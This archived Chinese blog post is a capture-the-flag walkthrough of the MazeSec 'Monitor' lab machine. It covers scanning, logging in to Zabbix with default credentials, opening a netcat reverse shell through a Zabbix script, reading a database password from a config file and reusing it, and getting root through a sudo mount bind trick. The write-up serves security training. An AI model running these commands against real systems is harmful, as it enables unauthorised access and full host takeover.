---
title: Monitor[MazeSec]
author: aristore
blog_name: Home | Aristore
blog_url: https://www.aristore.top/
source_url: https://www.aristore.top/posts/PenTest_MazeSec_Monitor
published_at: '2026-12-29'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags: []
summary: 渗透测试Monitor靶机，通过Zabbix默认凭证创建脚本反弹Shell，并利用sudo mount提权获取root权限。
license: 版权归原作者所有
content_hash: sha256:94c0f4f8d764c2692294fa660b07bc8ddf5dc502a0bce8fc54169b0df80d998e
---

> **原文标题**：Monitor[MazeSec]
> **作者 / 博客**：aristore（[Home | Aristore](https://www.aristore.top/)）
> **原文链接**：<https://www.aristore.top/posts/PenTest_MazeSec_Monitor>
> **发布日期**：2026-12-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 信息收集

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# arp-scan -l | grep PCS
3192.168.31.92   08:00:27:1d:29:60       PCS Systemtechnik GmbH
4
5┌──(root㉿kali)-[~]
6└─# IP=192.168.31.92
7
```

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# nmap -sV -sC -A $IP -Pn
3Starting Nmap 7.95 ( https://nmap.org ) at 2025-08-10 08:34 EDT
4Nmap scan report for Monitor (192.168.31.92)
5Host is up (0.00059s latency).
6Not shown: 996 closed tcp ports (reset)
7PORT     STATE SERVICE VERSION
822/tcp   open  ssh     OpenSSH 8.4p1 Debian 5+deb11u3 (protocol 2.0)
9| ssh-hostkey:
10|   3072 f6:a3:b6:78:c4:62:af:44:bb:1a:a0:0c:08:6b:98:f7 (RSA)
11|   256 bb:e8:a2:31:d4:05:a9:c9:31:ff:62:f6:32:84:21:9d (ECDSA)
12|_  256 3b:ae:34:64:4f:a5:75:b9:4a:b9:81:f9:89:76:99:eb (ED25519)
1380/tcp   open  http    Apache httpd 2.4.62 ((Debian))
14|_http-title: \xE7\x9B\x91\xE6\x8E\xA7\xE7\xB3\xBB\xE7\xBB\x9F\xE7\x99\xBB\xE5\xBD\x95
15|_http-server-header: Apache/2.4.62 (Debian)
16111/tcp  open  rpcbind 2-4 (RPC #100000)
17| rpcinfo:
18|   program version    port/proto  service
19|   100000  2,3,4        111/tcp   rpcbind
20|   100000  2,3,4        111/udp   rpcbind
21|   100000  3,4          111/tcp6  rpcbind
22|   100000  3,4          111/udp6  rpcbind
23|   100003  3           2049/udp   nfs
24|   100003  3           2049/udp6  nfs
25|   100003  3,4         2049/tcp   nfs
26|   100003  3,4         2049/tcp6  nfs
27|   100005  1,2,3      36034/udp6  mountd
28|   100005  1,2,3      38236/udp   mountd
29|   100005  1,2,3      38947/tcp6  mountd
30|   100005  1,2,3      41683/tcp   mountd
31|   100021  1,3,4      32829/tcp6  nlockmgr
32|   100021  1,3,4      33419/tcp   nlockmgr
33|   100021  1,3,4      41563/udp   nlockmgr
34|   100021  1,3,4      60724/udp6  nlockmgr
35|   100227  3           2049/tcp   nfs_acl
36|   100227  3           2049/tcp6  nfs_acl
37|   100227  3           2049/udp   nfs_acl
38|_  100227  3           2049/udp6  nfs_acl
392049/tcp open  nfs     3-4 (RPC #100003)
40MAC Address: 08:00:27:1D:29:60 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
41Device type: general purpose|router
42Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
43OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
44OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
45Network Distance: 1 hop
46Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
47
48TRACEROUTE
49HOP RTT     ADDRESS
501   0.59 ms Monitor (192.168.31.92)
51
52OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
53Nmap done: 1 IP address (1 host up) scanned in 8.21 seconds
```

# 目录扫描

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# gobuster dir -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -u http://$IP -x php,php3,txt,html,bk,bak,zip,tar,gz,shtml
3===============================================================
4Gobuster v3.6
5by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
6===============================================================
7[+] Url:                     http://192.168.31.92
8[+] Method:                  GET
9[+] Threads:                 10
10[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
11[+] Negative Status codes:   404
12[+] User Agent:              gobuster/3.6
13[+] Extensions:              html,bk,bak,tar,php3,zip,gz,shtml,php,txt
14[+] Timeout:                 10s
15===============================================================
16Starting gobuster in directory enumeration mode
17===============================================================
18/.php                 (Status: 403) [Size: 278]
19/.html                (Status: 403) [Size: 278]
20/index.php            (Status: 200) [Size: 1841]
21/upload               (Status: 301) [Size: 315] [--> http://192.168.31.92/upload/]
22/logout.php           (Status: 302) [Size: 0] [--> index.php]
23/dashboard.php        (Status: 302) [Size: 0] [--> index.php]
24/zabbix               (Status: 301) [Size: 315] [--> http://192.168.31.92/zabbix/]
25/.html                (Status: 403) [Size: 278]
26/.php                 (Status: 403) [Size: 278]
27/server-status        (Status: 403) [Size: 278]
28Progress: 2426160 / 2426171 (100.00%)
29===============================================================
30Finished
31===============================================================
```

直接打开尝试登录，随便试了下弱密码 `admin/admin` 就进去了，不过没啥用

扫出来`/zabbix` ，搜了下默认账密是`Admin/zabbix`

在 `Administration` - `Scripts` 创建脚本

![PenTest_MazeSec_Monitor-1](./images/01.webp)

text

```
1nc 192.168.31.58 23333 -e /bin/sh
```

kali 监听

text

```
1nc -lvp 23333
```

在 `Monitoring` - `Hosts` 运行脚本反弹shell

![PenTest_MazeSec_Monitor-2](./images/02.webp)

在 `/home/hyh/user.txt` 中取得 flag

![PenTest_MazeSec_Monitor-3](./images/03.webp)

flag

```
🚩flag{user-ab0e0561b1a833a6141ad2273744543c}
```

# 提权

现在用的 netcat shell 是一个非交互式 Shell，用起来很不方便，所以要先稳定 shell

按顺序执行：

cmd

```cmd
1script /dev/null -c bash
2Ctrl + Z
3stty raw -echo; fg
4reset xterm
5export TERM=xterm
6export SHELL=/bin/bash
```

查看 zabbix 的 web 配置文件

cmd

```cmd
1zabbix@Monitor:/$ find / -name 'zabbix.conf.php' 2>/dev/null
2/usr/share/zabbix/conf/zabbix.conf.php
3/etc/zabbix/web/zabbix.conf.php
4zabbix@Monitor:/$ cat /usr/share/zabbix/conf/zabbix.conf.php
5<?php
6// Zabbix GUI configuration file.
7
8$DB['TYPE']                             = 'MYSQL';
9$DB['SERVER']                   = 'localhost';
10$DB['PORT']                             = '0';
11$DB['DATABASE']                 = 'zabbix';
12$DB['USER']                             = 'zabbix';
13$DB['PASSWORD']                 = 'root123';
14
15// Schema name. Used for PostgreSQL.
16$DB['SCHEMA']                   = '';
17
18// Used for TLS connection.
19$DB['ENCRYPTION']               = false;
20$DB['KEY_FILE']                 = '';
21$DB['CERT_FILE']                = '';
22$DB['CA_FILE']                  = '';
23$DB['VERIFY_HOST']              = false;
24$DB['CIPHER_LIST']              = '';
25
26// Vault configuration. Used if database credentials are stored in Vault secrets manager.
27$DB['VAULT_URL']                = '';
28$DB['VAULT_DB_PATH']    = '';
29$DB['VAULT_TOKEN']              = '';
30
31// Use IEEE754 compatible value range for 64-bit Numeric (float) history values.
32// This option is enabled by default for new Zabbix installations.
33// For upgraded installations, please read database upgrade notes before enabling this option.
34$DB['DOUBLE_IEEE754']   = true;
35
36// Uncomment and set to desired values to override Zabbix hostname/IP and port.
37// $ZBX_SERVER                  = '';
38// $ZBX_SERVER_PORT             = '';
39
40$ZBX_SERVER_NAME                = 'Zabbix';
41
42$IMAGE_FORMAT_DEFAULT   = IMAGE_FORMAT_PNG;
43
44// Uncomment this block only if you are using Elasticsearch.
45// Elasticsearch url (can be string if same url is used for all types).
46//$HISTORY['url'] = [
47//      'uint' => 'http://localhost:9200',
48//      'text' => 'http://localhost:9200'
49//];
50// Value types stored in Elasticsearch.
51//$HISTORY['types'] = ['uint', 'text'];
52
53// Used for SAML authentication.
54// Uncomment to override the default paths to SP private key, SP and IdP X.509 certificates, and to set extra settings.
55//$SSO['SP_KEY']                        = 'conf/certs/sp.key';
56//$SSO['SP_CERT']                       = 'conf/certs/sp.crt';
57//$SSO['IDP_CERT']              = 'conf/certs/idp.crt';
58//$SSO['SETTINGS']              = [];
```

发现数据库密码是 `root123`，在 `/home` 下发现目录 `hyh`，尝试使用此密码登录用户 `hyh`

cmd

```cmd
1zabbix@Monitor:/$ ls /home
2hyh
3zabbix@Monitor:/$ su hyh
4Password:
5hyh@Monitor:/$ id
6uid=1000(hyh) gid=1000(hyh) groups=1000(hyh)
```

查看 sudo 权限

cmd

```cmd
1hyh@Monitor:/$ sudo -l
2Matching Defaults entries for hyh on Monitor:
3    env_reset, mail_badpass,
4    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin
5
6User hyh may run the following commands on Monitor:
7    (ALL) NOPASSWD: /usr/bin/mount
```

利用 mount 提权

cmd

```cmd
1hyh@Monitor:/$ sudo mount -o bind /bin/sh /bin/mount
2hyh@Monitor:/$ sudo mount
3# id
4uid=0(root) gid=0(root) groups=0(root)
5# cat /root/root.txt
6flag{root-deb15d884e04de6f6972b3c25e3cc11b}
```

flag

```
🚩flag{root-deb15d884e04de6f6972b3c25e3cc11b}
```
